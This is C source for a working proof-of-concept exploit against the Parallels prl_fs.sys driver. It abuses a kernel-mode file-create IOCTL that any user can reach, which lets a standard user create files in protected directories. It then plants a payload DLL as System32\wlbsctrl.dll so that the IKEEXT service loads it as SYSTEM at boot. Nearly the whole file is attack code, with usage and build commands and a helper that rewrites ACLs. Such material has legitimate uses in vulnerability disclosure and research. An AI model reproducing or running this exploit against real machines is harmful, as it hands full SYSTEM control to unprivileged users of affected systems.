// prlfs_lpe.c - Parallels prl_fs.sys (PrlMiniRdr) local privilege escalation PoC.
//
// Primitive: the user-openable control device \\.\PrlMiniRdrDN (DACL grants Everyone
// read) exposes DeviceIoControl 0x142000, whose handler calls ZwCreateFile in kernel
// mode (PreviousMode=KernelMode => the directory ACL is bypassed) on a caller-supplied
// NT path, with no caller access check and no reparse guard. A file that did not exist
// is created OWNED by the calling user, so the caller can then write arbitrary content.
// A file that already exists is only opened (FILE_OPEN_IF): its owner/DACL are kept and
// the write fails. Net result: attacker-controlled file CREATION at any absent filename
// whose parent directory exists, protected directories included, as a standard user.
//
// This PoC turns that into SYSTEM by planting a payload DLL into a protected directory
// as a "phantom" DLL that a SYSTEM service auto-loads (default: wlbsctrl.dll, loaded by
// the IKEEXT service at start/boot). On the next boot (IKEEXT is Auto-start) the payload
// runs as NT AUTHORITY\SYSTEM.
//
// Usage:
//   prlfs_lpe.exe                       # plant .\payload.dll as C:\Windows\System32\wlbsctrl.dll
//   prlfs_lpe.exe <winTargetPath> <srcFile>   # copy srcFile -> winTargetPath (target must not already exist)
//   prlfs_lpe.exe --touch <winTargetPath>     # just create an empty file at winTargetPath (proves protected-path create)
//
// Build (ARM64): cl /nologo /O1 prlfs_lpe.c /Fe:prlfs_lpe.exe /link advapi32.lib kernel32.lib
#include <windows.h>
#include <stdio.h>
#include <aclapi.h>

#define IOCTL_PRLFS_CREATE 0x142000
#define DEVICE L"\\\\.\\PrlMiniRdrDN"

// Create (ACL-bypassing) an arbitrary file via the prl_fs control IOCTL.
static BOOL prlfs_create(const wchar_t *winPath) {
    wchar_t nt[1024];
    _snwprintf(nt, 1024, L"\\??\\%s", winPath);
    HANDLE h = CreateFileW(DEVICE, FILE_READ_DATA, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        wprintf(L"[-] open %s failed (%lu) - is prl_fs loaded / are you in the guest?\n", DEVICE, GetLastError());
        return FALSE;
    }
    DWORD br = 0;
    DWORD inLen = (DWORD)(wcslen(nt) * sizeof(wchar_t));
    BOOL ok = DeviceIoControl(h, IOCTL_PRLFS_CREATE, (LPVOID)nt, inLen, NULL, 0, &br, NULL);
    DWORD err = GetLastError();
    CloseHandle(h);
    wprintf(L"[*] IOCTL 0x142000 create \"%s\" -> ok=%d err=%lu\n", nt, ok, ok ? 0 : err);
    return ok;
}

// Fallback: as the file's owner, grant the current user FullControl so we can write it.
static void grant_self_full(const wchar_t *winPath) {
    HANDLE tok = NULL; BYTE ub[256]; DWORD need = 0;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return;
    GetTokenInformation(tok, TokenUser, ub, sizeof(ub), &need);
    CloseHandle(tok);
    PSID sid = ((TOKEN_USER*)ub)->User.Sid;

    EXPLICIT_ACCESSW ea; ZeroMemory(&ea, sizeof(ea));
    ea.grfAccessPermissions = GENERIC_ALL;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = NO_INHERITANCE;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
    ea.Trustee.ptstrName = (LPWSTR)sid;

    PACL newDacl = NULL;
    if (SetEntriesInAclW(1, &ea, NULL, &newDacl) == ERROR_SUCCESS) {
        SetNamedSecurityInfoW((LPWSTR)winPath, SE_FILE_OBJECT, DACL_SECURITY_INFORMATION,
                              NULL, NULL, newDacl, NULL);
        LocalFree(newDacl);
    }
}

static BOOL write_file(const wchar_t *winPath, const unsigned char *data, DWORD len) {
    HANDLE t = CreateFileW(winPath, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (t == INVALID_HANDLE_VALUE) {
        wprintf(L"[*] direct write denied (%lu); fixing DACL as owner...\n", GetLastError());
        grant_self_full(winPath);
        t = CreateFileW(winPath, GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    }
    if (t == INVALID_HANDLE_VALUE) { wprintf(L"[-] write open failed (%lu)\n", GetLastError()); return FALSE; }
    DWORD wr = 0; BOOL ok = WriteFile(t, data, len, &wr, NULL); CloseHandle(t);
    wprintf(L"[+] wrote %lu bytes to %s\n", wr, winPath);
    return ok && wr == len;
}

static unsigned char *read_all(const wchar_t *path, DWORD *outLen) {
    HANDLE f = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) { wprintf(L"[-] open source %s failed (%lu)\n", path, GetLastError()); return NULL; }
    DWORD sz = GetFileSize(f, NULL);
    unsigned char *buf = (unsigned char*)malloc(sz);
    DWORD rd = 0; ReadFile(f, buf, sz, &rd, NULL); CloseHandle(f);
    *outLen = rd; return buf;
}

int wmain(int argc, wchar_t **argv) {
    wprintf(L"=== prl_fs.sys (PrlMiniRdr) arbitrary-file-write LPE PoC ===\n");

    if (argc >= 3 && wcscmp(argv[1], L"--touch") == 0) {
        return prlfs_create(argv[2]) ? 0 : 1;   // just prove protected-path create
    }

    const wchar_t *target = (argc >= 2) ? argv[1] : L"C:\\Windows\\System32\\wlbsctrl.dll";
    const wchar_t *src    = (argc >= 3) ? argv[2] : L"payload.dll";

    DWORD len = 0;
    unsigned char *buf = read_all(src, &len);
    if (!buf) return 1;

    if (!prlfs_create(target)) return 1;
    if (!write_file(target, buf, len)) return 1;

    wprintf(L"[+] Planted %s (%lu bytes) as a protected-dir file with no admin rights.\n", target, len);
    wprintf(L"[+] If this is a phantom DLL (e.g. wlbsctrl.dll), a SYSTEM service loads it\n");
    wprintf(L"[+] on next boot/service-start -> code execution as NT AUTHORITY\\SYSTEM.\n");
    return 0;
}
